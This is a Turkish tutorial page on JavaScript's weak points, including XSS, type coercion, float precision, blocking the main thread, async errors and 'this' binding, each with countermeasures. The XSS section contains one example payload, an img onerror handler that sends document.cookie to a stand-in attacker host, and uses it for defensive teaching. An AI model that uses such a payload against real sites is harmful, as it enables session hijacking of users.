---
title: JavaScript'in dezavantajları
description: JavaScript'in zayıf yönleri; istemci güvenliği, tip zorlaması, sayı hassasiyeti, tek iş parçacığı, asenkron karmaşıklık, bağımlılık riskleri ve her birine karşı alınan önlemler.
---

# JavaScript'in dezavantajları

Her programlama dilinin zayıf yönleri vardır. JavaScript'inkiler üç kaynaktan gelir:

- **Aceleyle tasarlanmış ilk sürüm.** Dilin ilk hali 1995'te çok kısa bir sürede hazırlandı. O günlerin bazı kararları sonradan hatalı görüldü, ama eski siteler bozulmasın diye değiştirilemedi.
- **Tarayıcıda çalışmanın doğası.** Kodunuz kullanıcının bilgisayarında, sizin denetiminiz dışında çalışır.
- **Ekosistemin büyüklüğü.** Milyonlarca hazır paket büyük kolaylık sağlar, ama her paket aynı zamanda bir risktir.

Bu sayfa her dezavantajı aynı düzenle ele alır: önce gereken kavramları tanıtır, sonra sorunu küçük bir örnekle gösterir, en sonda da pratikte nasıl önlendiğini gerekçesiyle anlatır. Buradaki bazı kavramlar (tip, fonksiyon, nesne gibi) [JavaScript'in özellikleri](./features) sayfasında daha ayrıntılı tanıtılır.

::: info Bu konuda
- İstemci tarafı güvenlik sınırları ve XSS saldırısı
- Dinamik ve zayıf tiplemenin yol açtığı hatalar, tip zorlaması tuhaflıkları
- Ondalıklı sayılardaki hassasiyet sorunu
- Tek iş parçacığı ve ağır hesaplamalar
- Asenkron kodun karmaşıklığı, `this` sözcüğünün değişken anlamı, eski tasarım kararları
- Tarayıcı farklılıkları, bağımlılık ve tedarik zinciri riskleri
- Performans sınırları, bellek sızıntıları, SEO, hata ayıklama ve araç karmaşası
- Her dezavantaja karşı alınan önlemler ve nedenleri
:::

## 1. İstemci tarafı güvenlik

Önce iki kavram:

- **İstemci** (**client**): Kullanıcının cihazında çalışan taraftır; web'de bu, kullanıcının tarayıcısıdır.
- **Sunucu** (**server**): Sitenin dosyalarını ve verilerini tutan, sizin denetiminizdeki bilgisayardır.

Tarayıcının bir sayfayı çalıştırabilmesi için sayfanın JavaScript kodunu **indirmesi** gerekir. İndirilen her şey artık kullanıcının elindedir. Kullanıcı bu kodu tarayıcının geliştirici araçlarıyla (**DevTools**, çoğu tarayıcıda F12 tuşu) okuyabilir, çalışırken değiştirebilir ya da JavaScript'i tamamen kapatabilir. Hatta tarayıcıyı hiç kullanmadan, kendi yazdığı bir programla sunucunuza doğrudan istek gönderebilir.

Bundan iki kesin kural çıkar.

::: danger Gizli bilgiyi istemci koduna koymayın
API anahtarları, veritabanı şifreleri ve gizli iş kuralları tarayıcıya giden JavaScript'e yazılmamalıdır. Kodu küçültmek (**minification**: boşlukları silip adları kısaltmak) ya da karıştırmak (**obfuscation**: kodu bilerek okunmaz hale getirmek) onu gizlemez; yalnızca okumayı zorlaştırır. Kararlı biri her zaman çözer.
:::

::: danger İstemcideki doğrulamaya güvenmeyin
Tarayıcıda yapılan form doğrulaması ("e-posta adresi geçersiz" uyarısı gibi) kullanıcıya hızlı geri bildirim vermek içindir, güvenlik için değil. Kullanıcı bu kontrolü kolayca atlatabilir. Bu yüzden gelen her veriyi **sunucuda yeniden doğrulayın** ve "bu kullanıcı bu işlemi yapabilir mi?" sorusunu (yetki kontrolünü) her zaman sunucuda yanıtlayın.
:::

### Siteler arası betik çalıştırma (XSS)

**Siteler arası betik çalıştırma** (**Cross-Site Scripting**, kısaca **XSS**), bir saldırganın başka birinin sitesine kendi JavaScript kodunu sokup o sitenin ziyaretçilerinin tarayıcısında çalıştırmasıdır. Saldırganın kodu sitenin kendi koduymuş gibi çalıştığı için sayfadaki her şeye erişir.

En sık nedeni, kullanıcıdan gelen bir metnin sayfaya **HTML olarak** eklenmesidir. Bir yorum sistemi düşünün. Saldırgan, yorum kutusuna düz bir metin yerine HTML kodu yazar:

```js
// Saldırganın yorum olarak gönderdiği metin
const yorum = '<img src="x" onerror="fetch(\'https://saldirgan.example/?c=\' + document.cookie)">'

const kutu = document.querySelector('#yorumlar') // sayfadaki yorum alanı

// Yanlış: metin HTML olarak yorumlanır, saldırganın kodu çalışır
kutu.innerHTML = yorum

// Doğru: metin olduğu gibi, harfi harfine gösterilir
kutu.textContent = yorum
```

Yanlış satırda neler olduğunu adım adım izleyelim:

1. `innerHTML`, kendisine verilen metni HTML kodu olarak okur. Tarayıcı metindeki `<img>` etiketini görür ve sayfaya bir resim öğesi ekler.
2. Resmin adresi `x` geçersiz olduğu için resim yüklenemez. Tarayıcı bu durumda `onerror` özniteliğine yazılmış JavaScript kodunu çalıştırır.
3. Bu kod, `document.cookie` ile sitenin çerezlerini okur ve `fetch` ile saldırganın sunucusuna gönderir. Çerezler arasında kullanıcının oturum bilgisi varsa saldırgan artık o kullanıcı gibi davranabilir.

`textContent` ise metni HTML olarak hiç yorumlamaz. Kullanıcı ekranda `<img src="x" ...>` yazısını görür; hiçbir kod çalışmaz.

::: tip Akılda tutun
Kullanıcıdan gelen hiçbir metni HTML olarak sayfaya koymayın. Metin her zaman metin olarak kalmalı.
:::

XSS'e karşı birkaç katmanlı önlem birlikte kullanılır. Her biri ayrı bir açığı kapatır:

- **Metni `textContent` ile ekleyin.** Saldırının kaynağını kurutan asıl önlem budur; metin HTML olarak yorumlanmadığı için içine gizlenmiş kod çalışamaz.
- **HTML eklemek zorundaysanız temizleyin.** Kullanıcının kalın yazı, bağlantı gibi biçimlendirmeler kullanabilmesi gerekiyorsa metni bir **temizleyiciden** (**sanitizer**, örneğin DOMPurify) geçirin. Temizleyici zararsız etiketleri bırakır, `onerror` gibi kod çalıştırabilen kısımları siler.
- **İçerik Güvenliği Politikası tanımlayın.** **İçerik Güvenliği Politikası** (**Content Security Policy**, CSP), sunucunun tarayıcıya gönderdiği bir kurallar listesidir: "Bu sayfada yalnızca şu adreslerden gelen betikleri çalıştır" der. İlk önlem bir yerde atlansa bile tarayıcı, sayfaya sızan kodu çalıştırmayı reddeder.
- **Oturum çerezlerini `HttpOnly` yapın.** `HttpOnly` işaretli bir çerezi JavaScript okuyamaz; `document.cookie` onu göstermez. Böylece bir XSS açığı olsa bile oturum bilgisi çalınamaz.
- **Framework'ün korumasını atlatmayın.** React, Vue gibi framework'ler ekrana yazdıkları metni otomatik olarak **kaçışlar** (**escaping**), yani HTML için özel anlamı olan `<` ve `>` gibi karakterleri zararsız hale getirir. Bu korumayı devre dışı bırakan özellikleri (React'te `dangerouslySetInnerHTML`, Vue'da `v-html`) kullanıcı verisiyle kullanmayın.

## 2. Dinamik ve zayıf tiplemenin yol açtığı hatalar

Bir değerin **tipi** (**type**), onun ne tür bir veri olduğunu söyler: `42` bir sayıdır (number), `'merhaba'` bir metindir (**string**), `true` bir mantıksal değerdir (boolean).

JavaScript iki açıdan "esnek" bir dildir:

- **Dinamik tiplidir.** Bir değişkenin tipini önceden yazmazsınız; tipler ancak kod çalışırken, yani **çalışma anında** (**at runtime**) denetlenir.
- **Zayıf tiplidir.** Farklı tipteki iki değer bir işlemde karşılaşırsa JavaScript hata vermek yerine birini öteki tipe kendiliğinden çevirir.

Java ya da C# gibi dillerde kod çalıştırılmadan önce bir **derleyiciden** (**compiler**) geçer ve derleyici tip hatalarını o aşamada yakalar. JavaScript'te böyle bir ön kontrol yoktur. Bu yüzden hatalar ancak kod o satıra geldiğinde, çoğu zaman da kullanıcının önünde ortaya çıkar.

Aşağıdaki fonksiyon bir alışveriş sepetindeki ürünlerin fiyatlarını toplar:

```js
function toplamFiyat(sepet) {
  let toplam = 0
  for (const urun of sepet.urunler) { // sepetteki her ürün için
    toplam = toplam + urun.fiyat      // fiyatı toplama ekle
  }
  return toplam
}

toplamFiyat({ urunler: [{ fiyat: 10 }, { fiyat: 5 }] })
// → 15 (beklenen sonuç)

toplamFiyat({})
// → TypeError: sepet.urunler is not iterable

toplamFiyat({ urunler: [{ fiyat: '10' }, { fiyat: 5 }] })
// → '0105' (hata bile vermez!)
```

İlk çağrı doğru çalışır. Diğer ikisi iki farklı sorunu gösterir:

- **İkinci çağrıda** sepette `urunler` diye bir liste yoktur. `sepet.urunler` bu yüzden `undefined` (tanımsız) olur ve üzerinde dolaşılamaz. Program bu satırda bir **`TypeError`** (tip hatası) ile durur. Bir derleyici bu hatayı kod çalışmadan önce bildirebilirdi; JavaScript'te ise ancak bu satır çalıştığında fark edilir.
- **Üçüncü çağrıda** ilk fiyat sayı yerine metin olarak (`'10'`) gelmiştir; örneğin bir form alanından okunmuştur. `0 + '10'` işleminde JavaScript sayıyı metne çevirir ve iki metni yan yana ekler: `'010'`. Ardından `'010' + 5` yine metin birleştirmedir: `'0105'`. Program hata vermeden yanlış bir sonuç üretir. Bu, ilk durumdan daha tehlikelidir, çünkü sorun ancak biri ekranda "0105 TL" gördüğünde anlaşılır.

::: tip Akılda tutun
JavaScript tip hatalarını önceden yakalamaz. Ya çalışma anında `TypeError` alırsınız ya da, daha kötüsü, hiç hata almadan yanlış sonuç.
:::

Bu sorunlar, hataları kullanıcıya ulaşmadan önce yakalayan araçlarla önlenir:

- **TypeScript ya da JSDoc ile tip denetimi.** TypeScript, JavaScript'e tip bilgisi ekleyen bir dildir. Kodu çalıştırmadan önce denetler ve "`fiyat` bir sayı olmalıydı, burada metin veriyorsunuz" gibi hataları siz yazarken gösterir. JSDoc ise aynı bilgiyi düz JavaScript dosyasına yorum olarak yazmanızı sağlar. Ayrıntılar: [JavaScript ve TypeScript ilişkisi](./javascript-and-typescript).
- **Statik analiz aracı (linter).** ESLint gibi bir **linter**, kodu çalıştırmadan okuyup hataya açık kalıpları işaretler.
- **Birim testleri.** Fonksiyonu küçük örneklerle otomatik olarak deneyen testler, yanlış sonuçları siz fark etmeden yakalar.
- **Dışarıdan gelen veriyi doğrulama.** Form alanları, API yanıtları ve dosyalar gibi kodunuzun denetlemediği kaynaklardan gelen veri, tip denetiminin göremeyeceği bir alandır. Bu veriyi kullanmadan önce bir şema kütüphanesiyle (Zod, Valibot) "beklediğim biçimde mi?" diye kontrol edin.
- **Açık dönüşüm.** Bir değerin sayı olması gerekiyorsa onu kendiniz çevirin: `toplam + Number(urun.fiyat)`.

## 3. Tip zorlaması tuhaflıkları

Bir önceki bölümde JavaScript'in farklı tipleri kendiliğinden birbirine çevirdiğini gördük. Bu otomatik dönüşüme **tip zorlaması** (**type coercion**) denir. Kuralları bellidir ama her zaman sezgisel değildir.

En bilinen örnek, `+` ile `-` operatörlerinin farklı davranmasıdır:

```js
'10' + 1  // → '101'
'10' - 1  // → 9
```

- `+` operatörünün iki görevi vardır: sayıları toplamak ve metinleri birleştirmek. İki taraftan biri metinse JavaScript **birleştirmeyi** seçer, sayıyı da metne çevirir: `'10' + '1'`, yani `'101'`.
- `-` operatörünün ise tek görevi vardır: çıkarma. Bu yüzden JavaScript metni sayıya çevirir: `10 - 1`, yani `9`.

Aşağıdaki tablo, sık karşılaşılan şaşırtıcı sonuçları ve nedenlerini gösterir:

| İfade | Sonuç | Neden |
| --- | --- | --- |
| `'10' + 1` | `'101'` | `+` operatörünün bir tarafı string ise birleştirme yapılır. |
| `'10' - 1` | `9` | `-` yalnızca sayılarla çalışır; string sayıya çevrilir. |
| `true + true` | `2` | Sayıya çevrilince `true` değeri `1` olur. |
| `[] + []` | `''` | Boş diziler boş string'e çevrilir; iki boş string birleşir. |
| `[] + {}` | `'[object Object]'` | Boş dizi `''` olur, nesne de `'[object Object]'` metnine çevrilir. |
| `[] == false` | `true` | `==` iki tarafı da sayıya çevirir: `[]` önce `''`, sonra `0` olur; `false` de `0` olur. |
| `null == 0` | `false` | `==` için `null` yalnızca `undefined`'a eşittir; sayıya çevrilmez. |
| `null >= 0` | `true` | `>=` gibi karşılaştırmalarda ise `null` sayıya, yani `0`'a çevrilir. |
| `NaN === NaN` | `false` | `NaN` ("sayı değil") hiçbir değere, kendisine bile eşit değildir. |
| `typeof NaN` | `'number'` | `NaN`, sayı tipinin "geçersiz sonuç" anlamına gelen özel bir değeridir. |
| `typeof null` | `'object'` | Dilin ilk sürümünden kalan, düzeltilemeyen bir hatadır. |
| `[10, 9, 1].sort()` | `[1, 10, 9]` | `sort` varsayılan olarak değerleri metne çevirip karakter karakter karşılaştırır; `'1'` ile başlayan `'10'`, `'9'`'dan önce gelir. |
| `parseInt('08abc')` | `8` | `parseInt` baştan okumaya başlar, sayı olmayan ilk karakterde durur. |
| `Math.max()` | `-Infinity` | Hiç değer verilmezse "en büyük" için başlangıç noktası eksi sonsuzdur. |

Son iki satır aslında tip zorlaması değil, ama aynı türden "şaşırtan varsayılanlar" oldukları için burada yer alır.

::: tip Akılda tutun
Dönüşümü JavaScript'e bırakmayın; ihtiyacınız olan tipe kendiniz çevirin.
:::

Bu tuzaklardan korunmanın yolları ve nedenleri:

- **`===` ve `!==` kullanın.** `==` karşılaştırmadan önce tip zorlaması yapar; `===` (**katı eşitlik**) ise hiçbir dönüşüm yapmaz, tipler farklıysa doğrudan `false` der. Böylece `[] == false` gibi sürprizler ortadan kalkar.
- **Dönüşümü açıkça yazın.** `Number('10') + 1` yazdığınızda ne istediğiniz hem JavaScript için hem de kodu okuyan için bellidir.
- **`isNaN` yerine `Number.isNaN` kullanın.** Eski `isNaN` fonksiyonu önce değeri sayıya çevirir; bu yüzden `isNaN('abc')` sonucu `true` olur. `Number.isNaN` ise yalnızca gerçekten `NaN` olan değer için `true` döner.
- **Sayıları sıralarken karşılaştırma fonksiyonu verin.** `[10, 9, 1].sort((a, b) => a - b)` sonucu `[1, 9, 10]` olur. `sort`, iki değeri bu fonksiyona verir; fonksiyonun sonucu negatifse `a` öne, pozitifse `b` öne yerleşir.
- **TypeScript kullanın.** TypeScript, `'10' - 1` gibi tipleri karıştıran işlemlerin çoğunu daha kod çalışmadan hata olarak gösterir.

## 4. Ondalıklı sayılarda hassasiyet

Bilgisayar sayıları **ikili tabanda** (**binary**), yani yalnızca 0 ve 1 rakamlarıyla saklar. Bunun ondalık sayılar için bir sonucu vardır.

Gündelik hayattan bir benzetme: 1/3 kesrini onluk tabanda tam olarak yazamazsınız; `0,3333...` diye sonsuza kadar sürer ve bir yerde kesip yuvarlamak zorunda kalırsınız. İkili tabanda da `0.1` ve `0.2` gibi sayılar sonsuza kadar süren basamaklara dönüşür. Bilgisayar onları sınırlı bir alana sığdırmak için yuvarlar.

JavaScript'te sayılar **IEEE 754** standardındaki 64 bitlik **kayan noktalı sayı** (**floating-point number**) biçiminde saklanır. Bu biçim yaklaşık 15–17 anlamlı basamağı doğru tutar; ötesi yuvarlanır. Yuvarlanmış iki değeri topladığınızda küçük hatalar görünür hale gelir:

```js
0.1 + 0.2            // → 0.30000000000000004
0.1 + 0.2 === 0.3    // → false
1.005.toFixed(2)     // → '1.00' (beklenen '1.01')
9007199254740993     // → 9007199254740992 (son basamak değişti!)
```

- **İlk iki satır:** `0.1` ve `0.2` bellekte tam olarak bu değerler değil, bunlara çok yakın değerler olarak durur. Toplamları da `0.3`'e çok yakın ama ondan farklı bir sayı çıkar.
- **Üçüncü satır:** `1.005` bellekte aslında `1.00499999999999989...` olarak saklanır. `toFixed(2)` bu değeri iki basamağa yuvarlarken aşağı yuvarlar.
- **Dördüncü satır:** Bu biçim tam sayıları da ancak belli bir sınıra kadar tam tutabilir. Bu sınır **`Number.MAX_SAFE_INTEGER`**, yani `9007199254740991` (2⁵³ − 1) değeridir. Daha büyük tam sayılarda bazı değerler temsil edilemez ve en yakın değere yuvarlanır.

Bu bir JavaScript hatası değildir. Aynı standardı kullanan Python, Java ve C gibi dillerde de `0.1 + 0.2` aynı sonucu verir. Fark şudur: o dillerde ayrı bir tam sayı tipi de vardır; JavaScript'te ise varsayılan olarak her sayı bu biçimdedir.

::: warning Para hesaplarında ondalıklı sayı kullanmayın
Ondalıklı sayılardaki küçük hatalar, binlerce işlemde birikerek kuruş farklarına dönüşebilir. Bunun yerine:

- **Tutarları en küçük birimde, tam sayı olarak tutun.** Lira yerine kuruş kullanın: 19,99 TL'yi `1999` olarak saklayın. Tam sayılar güvenli sınırın altında kaldıkça hatasız toplanır ve çıkarılır.
- **Gerekirse bir ondalık kütüphanesi kullanın.** decimal.js ya da big.js gibi kütüphaneler sayıları onluk tabanda saklar ve bu yuvarlama sorununu yaşamaz.
- **Çok büyük tam sayılar için `BigInt` kullanın.** `9007199254740993n` gibi sonuna `n` eklenen sayılar istenen büyüklükte tam sayıları hatasız tutar.
- **Yalnızca gösterirken biçimlendirin.** Kuruş cinsinden tutarı ekrana yazarken çevirin: `new Intl.NumberFormat('tr-TR', { style: 'currency', currency: 'TRY' }).format(1999 / 100)` sonucu `'₺19,99'` olur.

ES2026 ile dile eklenen `Math.sumPrecise` fonksiyonu, uzun bir sayı listesi toplanırken her adımda biriken yuvarlama hatalarını önler. Ancak `0.1` gibi bir değerin baştan tam saklanamamasını çözmez; ayrıca henüz her ortamda bulunmaz (örneğin Node.js 24'te yoktur).
:::

## 5. Tek iş parçacığı ve ağır hesaplamalar

Bir **iş parçacığı** (**thread**), bilgisayarın komutları sırayla, birer birer yürüten bir "işçisi" gibi düşünülebilir. JavaScript kodunuz tek bir iş parçacığında çalışır; buna **ana iş parçacığı** (**main thread**) denir.

Tarayıcıda bu tek işçinin başka görevleri de vardır: tıklamalara ve tuş basışlarına yanıt vermek, sayfayı ekrana yeniden çizmek. İşçi sizin kodunuzla meşgulken bu görevlere sıra gelmez. Bu yüzden uzun süren bir hesaplama (büyük bir listeyi sıralamak, bir görüntüyü işlemek, çok turlu bir döngü) sürdüğü sürece sayfayı **dondurur**.

Aşağıdaki kod, ana iş parçacığını bilerek üç saniye meşgul eder:

```js
const bitis = Date.now() + 3000 // şu andan 3000 ms (3 saniye) sonrası
while (Date.now() < bitis) {
  // hiçbir şey yapmadan dön, süre dolana kadar
}
```

`Date.now()` o anki zamanı milisaniye cinsinden verir. Döngü, saat `bitis` anına gelene kadar durmadan döner. Bu üç saniye boyunca kullanıcı bir düğmeye tıklarsa hiçbir şey olmaz; animasyonlar durur, sayfa kaydırılamaz. Tarayıcı tıklamayı kaybetmez ama ancak döngü bittiğinde işleyebilir.

50 milisaniyeden uzun süren işlere **uzun görev** (**long task**) denir. Bu süreyi aşan görevler, kullanıcının fark edebileceği gecikmeler yaratır. Aşağıdaki şekil, uzun bir görevin bir tıklamayı nasıl beklettiğini ve aynı iş parçalara bölündüğünde ne olduğunu gösterir:

<MainThreadBlockingDiagram />

Node.js'te de durum aynıdır: Bir sunucu uzun bir hesaplama yaparken o sırada gelen **tüm istekler** bekler. Bir kullanıcının ağır isteği, diğer bütün kullanıcıları yavaşlatır.

::: tip Akılda tutun
Ana iş parçacığı tek kişilik bir tezgahtır. Orada uzun süren her iş, arkadaki herkesi bekletir.
:::

Çözümler, ağır işi ya ana iş parçacığından uzaklaştırmaya ya da onu kısa parçalara bölmeye dayanır:

- **İşi ayrı bir iş parçacığına taşıyın.** Tarayıcıda **Web Worker**, Node.js'te `worker_threads` modülü, kodu ikinci bir işçide çalıştırır. Ana iş parçacığı bu sırada sayfayla ilgilenmeye devam eder. Worker sayfadaki öğelere doğrudan erişemez; ana iş parçacığıyla mesaj göndererek haberleşir.
- **İşi küçük parçalara bölün.** Büyük bir listeyi tek seferde değil, örneğin yüzer yüzer işleyin. Her parçadan sonra kısa bir ara verin (`setTimeout` ile ya da destekleyen tarayıcılarda `scheduler.yield()` ile). Bu aralarda tarayıcı bekleyen tıklamaları işler ve ekranı günceller.
- **Hesabı hızlandırın.** Çok yoğun hesaplamalar **WebAssembly** ile yapılabilir. WebAssembly, C++ ya da Rust gibi dillerde yazılıp tarayıcıda neredeyse yerel hızda çalışan bir kod biçimidir. Ana iş parçacığında çalışırsa o da arayüzü bekletir; bu yüzden en iyi sonuç bir Worker içinde çalıştırıldığında alınır.
- **Sunucuda ağır işi ayırın.** Rapor üretmek, video dönüştürmek gibi işleri isteği karşılayan sunucuya değil, bir **iş kuyruğuna** (**job queue**) ve onu işleyen ayrı servislere verin. Sunucu isteğe hemen yanıt verir, iş arka planda yapılır.

## 6. Asenkron kodun karmaşıklığı

Önceki bölümde, ana iş parçacığını bekletmenin ne kadar zararlı olduğunu gördük. Peki ağdan veri indirmek gibi saniyeler sürebilecek işler ne olacak? JavaScript bunları **asenkron** (**asynchronous**) yürütür:

- **Senkron** kod bir işi başlatır ve bitmesini **bekler**; o sırada başka hiçbir şey yapılmaz.
- **Asenkron** kod bir işi başlatır, "bitince bana haber ver" der ve beklemeden devam eder. İş bittiğinde, önceden verilmiş bir fonksiyon sonucu işler.

İşin bitince çalıştırılmak üzere verilen fonksiyona **geri çağırma fonksiyonu** (**callback**) denir. Sonradan dile eklenen **Promise**, "ileride gelecek bir sonucu" temsil eden bir nesnedir; `async` ve `await` sözcükleri de Promise'lerle çalışan kodu düz, sırayla okunan kod gibi yazmanızı sağlar. Bu yapılar ilerleyen bölümlerde ayrıntılı anlatılacak. Burada yalnızca en sık yapılan hatalara bakacağız.

### İç içe geri çağırmalar

Birbirine bağlı işleri geri çağırmalarla yazdığınızda her adım bir öncekinin içine girer:

```js
kullaniciyiGetir(id, (kullanici) => {
  siparisleriGetir(kullanici, (siparisler) => {
    faturayiGetir(siparisler[0], (fatura) => {
      console.log(fatura)
    })
  })
})
```

Önce kullanıcı getirilir; o gelince siparişleri, onlar gelince fatura. Her adım bir öncekinin geri çağırmasının içinde olduğu için kod sağa doğru kayar. Hata yönetimi eklendikçe okunmaz hale gelir. Bu duruma **geri çağırma cehennemi** (**callback hell**) denir. Aynı akış `async`/`await` ile düz bir sıra olarak yazılabilir:

```js
const kullanici = await kullaniciyiGetir(id)
const siparisler = await siparisleriGetir(kullanici)
const fatura = await faturayiGetir(siparisler[0])
console.log(fatura)
```

### Yakalanmayan hatalar

Asenkron bir iş başarısız olduğunda Promise **reddedilir** (**rejected**). Bu hatayı yakalayan bir kod yoksa buna **yakalanmayan Promise reddi** (**unhandled promise rejection**) denir:

```js
async function veriGetir() {
  throw new Error('Sunucuya ulaşılamadı') // bir hata oluştu
}

veriGetir() // sonucu ne bekleniyor ne de hatası yakalanıyor
```

Tarayıcıda bu hata yalnızca geliştirici konsolunda görünür; kullanıcı hiçbir şey fark etmez, ama ilgili özellik sessizce çalışmaz. Node.js'te ise (15. sürümden beri) yakalanmayan bir red, programın tamamını sonlandırır. Bir sunucu için bu, bütün kullanıcıların bağlantısının kopması demektir.

### Gereksiz yere sırayla beklemek

`await`, her kullanıldığı yerde işin bitmesini bekler. Birbirinden bağımsız iki isteği art arda `await` ile yazarsanız, ikincisi birincinin bitmesini boş yere bekler:

```js
async function sayfayiYukle() {
  // Yavaş: ikinci istek, birincisi bitince başlar (toplam süre = iki sürenin toplamı)
  const profil = await fetch('/api/profil')
  const bildirimler = await fetch('/api/bildirimler')

  // Hızlı: iki istek aynı anda başlar (toplam süre ≈ uzun olanın süresi)
  const [profil2, bildirimler2] = await Promise.all([
    fetch('/api/profil'),
    fetch('/api/bildirimler')
  ])
}
```

`Promise.all`, kendisine verilen bütün işleri aynı anda başlatır ve hepsi bitince sonuçları aynı sırayla bir liste olarak verir. Buradaki `fetch`, tarayıcının ağdan veri isteyen fonksiyonudur.

### Yarış durumları

Asenkron işler, başlatıldıkları sırayla bitmek zorunda değildir. Bir arama kutusu düşünün: Kullanıcı hızla "ja", sonra "java" yazar. İki arama isteği gider. "ja" isteği daha yavaş yanıtlanırsa en son o gelir ve ekranda "java" yerine "ja" sonuçları kalır. Sonucun, işlerin bitiş sırasına göre değişmesine **yarış durumu** (**race condition**) denir.

Çözümlerden biri, yeni arama başlarken eskisini iptal etmektir. Bunun için tarayıcıların ve Node.js'in sağladığı `AbortController` kullanılır:

```js
let denetleyici // son aramanın iptal düğmesi

async function ara(sorgu) {
  denetleyici?.abort()                // önceki arama sürüyorsa iptal et
  denetleyici = new AbortController() // bu arama için yeni bir iptal düğmesi
  const yanit = await fetch(`/ara?q=${encodeURIComponent(sorgu)}`, {
    signal: denetleyici.signal        // fetch'e iptal düğmesini bağla
  })
  return yanit.json()
}
```

Her `ara` çağrısı önce bir önceki aramanın denetleyicisinin `abort()` metodunu çağırır; bu, o isteği keser. `?.` işareti, `denetleyici` henüz boşsa (ilk aramada) hata vermeden bu adımı atlar. İptal edilen `fetch` bir `AbortError` hatasıyla reddedilir; bu beklenen bir durum olduğu için onu çağıran yerde yakalayıp yok saymanız gerekir.

::: tip Akılda tutun
Asenkron her işin üç sorusu vardır: Hatası nerede yakalanıyor? Başka işlerle aynı anda yürüyebilir mi? Sonucu geç gelirse ne olacak?
:::

Bu hatalara karşı alınan önlemler:

- **`async`/`await` kullanın.** İç içe geri çağırmalar yerine düz, sırayla okunan kod yazarsınız; hataları da sıradan `try`/`catch` bloklarıyla yakalarsınız.
- **Her asenkron işin hatasını yakalayın.** `await` kullanılan yeri `try`/`catch` içine alın ya da Promise'e `.catch(...)` ekleyin. Hiçbir hata sahipsiz kalmamalı.
- **Bağımsız işleri birlikte başlatın.** `Promise.all` hepsinin başarılı olmasını bekler, biri başarısız olursa hemen reddedilir. `Promise.allSettled` ise başarılı ya da başarısız, hepsinin bitmesini bekler ve her birinin sonucunu ayrı ayrı bildirir.
- **Eskiyen işleri iptal edin.** `AbortController` ile sonucu artık gerekmeyen istekleri kesin.
- **Araçlardan yardım alın.** typescript-eslint'in `no-floating-promises` kuralı, sonucu beklenmeyen ya da hatası yakalanmayan Promise'leri işaretler.

## 7. `this` sözcüğünün değişken anlamı

Bu dezavantajı anlamak için önce iki kavramı tanıyalım.

- **Nesne** (**object**): Birbiriyle ilgili verileri ve işlemleri tek bir adın altında toplayan yapıdır. Aşağıdaki örnekte `sayac` adlı bir nesne var.
- **Metot** (**method**): Bir nesnenin içinde duran fonksiyondur. Metot çoğu zaman kendi nesnesinin verisiyle çalışır. Metodun içinden "beni çağıran nesne" anlamında **`this`** sözcüğü kullanılır.

```js
const sayac = {
  deger: 0,          // nesnenin verisi: bir sayı
  artir() {          // nesnenin metodu: sayıyı bir artırır
    this.deger++
  }
}

sayac.artir()
console.log(sayac.deger) // → 1
```

`sayac.artir()` yazdığınızda, çağrının noktasının solunda `sayac` durur. JavaScript bu çağrı için `this`'e `sayac` değerini verir. Böylece `this.deger++` satırı, o anda `sayac.deger++` olarak çalışır ve sayı 0'dan 1'e çıkar.

### Sorun: `this` yazıldığı yere göre değil, çağrıldığı biçime göre belirlenir

Java ve C# gibi dillerde bir metodun içindeki `this` her zaman o metodun ait olduğu nesnedir; bu hiç değişmez. JavaScript'te ise `this`'in değeri **her çağrıda yeniden** belirlenir ve metodun nerede yazıldığına değil, **nasıl çağrıldığına** bakılır. Akılda tutmanız gereken basit kural şudur:

> Çağrıda noktanın solunda hangi nesne varsa, `this` odur. Nokta yoksa `this` de yoktur.

Metodu nesneden ayırıp tek başına çağırdığınızda nokta ortadan kalkar:

```js
const f = sayac.artir  // metodu çağırmadık, yalnızca başka bir ada kopyaladık
f()                    // noktasız çağrı: this artık sayac değil
```

Bu satırın sonucu, kodun hangi modda çalıştığına göre değişir:

- **Katı modda** (**strict mode**) `this` değeri `undefined` olur. `undefined.deger` okunamayacağı için kod hemen hata verir: `TypeError: Cannot read properties of undefined (reading 'deger')`. Modüller ve sınıflar her zaman katı moddadır.
- **Normal (gevşek) modda** `this`, küresel nesneye (tarayıcıda `window`) döner. Kod **hata vermez**; `sayac.deger` yerine küresel nesnede `deger` adında yeni bir değişken oluşur ve değeri `NaN` olur. `sayac.deger` hiç değişmez. Hata mesajı olmadığı için bu, ilk durumdan daha tehlikelidir.

Katı modun ne olduğu [Katı mod (Strict Mode)](../02-basic-syntax/strict-mode) konusunda ayrıntılı anlatılır.

### Gerçek hayatta nerede karşınıza çıkar?

Kimse bilerek `const f = sayac.artir` yazmaz. Sorun, bir metodu **başka bir koda teslim ettiğinizde** ortaya çıkar. Bir metodu parantezsiz yazıp bir zamanlayıcıya ya da düğmeye verdiğinizde, onu ne zaman ve nasıl çağıracağına artık o kod karar verir; sizin yazdığınız nokta kaybolur.

| Çağrı | Metodu kim çağırır? | `this` | Sonuç |
| --- | --- | --- | --- |
| `sayac.artir()` | Siz, noktayla | `sayac` | Doğru çalışır |
| `setTimeout(sayac.artir, 1000)` | Tarayıcının zamanlayıcısı, noktasız | `window` | `sayac.deger` artmaz |
| `dugme.addEventListener('click', sayac.artir)` | Tarayıcı, düğmenin adına | `dugme` | `sayac.deger` artmaz |

### Nasıl korunursunuz?

Çözümün özü, metodu çağrılırken yine `sayac` ile birlikte çağrılacak hale getirmektir. İki yaygın yol vardır:

```js
// 1. Metodu küçük bir fonksiyonun içine sarın
setTimeout(() => sayac.artir(), 1000)

// 2. this'i bind ile kalıcı olarak bağlayın
setTimeout(sayac.artir.bind(sayac), 1000)
```

1. **Sarmalama:** `() => sayac.artir()` yeni ve küçük bir fonksiyondur. Zamanlayıcıya artık `artir`'i değil, bu küçük fonksiyonu verirsiniz. Bir saniye sonra zamanlayıcı onu çağırır, o da içinde `sayac.artir()` yazdığı için metodu noktayla, yani doğru biçimde çağırır. Buradaki `=>` ile yazılan yapıya **ok fonksiyonu** (**arrow function**) denir.
2. **Bağlama:** `sayac.artir.bind(sayac)`, `artir`'in bir kopyasını üretir; bu kopyada `this` her zaman `sayac`'tır. Kopyayı kim, nasıl çağırırsa çağırsın `this` değişmez.

::: tip Akılda tutun
Bir metodu parantezsiz yazıp başka bir yere veriyorsanız (`sayac.artir`), `this` kaybolabilir. Ya sarmalayın (`() => sayac.artir()`) ya da bağlayın (`sayac.artir.bind(sayac)`).
:::

Bu davranış bir yazılım hatası değil, dilin bilinçli bir tasarım tercihidir. Ama yeni başlayanların en sık takıldığı konulardan biridir. Fonksiyonlar, ok fonksiyonları ve `this` ilerleyen bölümlerde ayrıntılı anlatılacak.

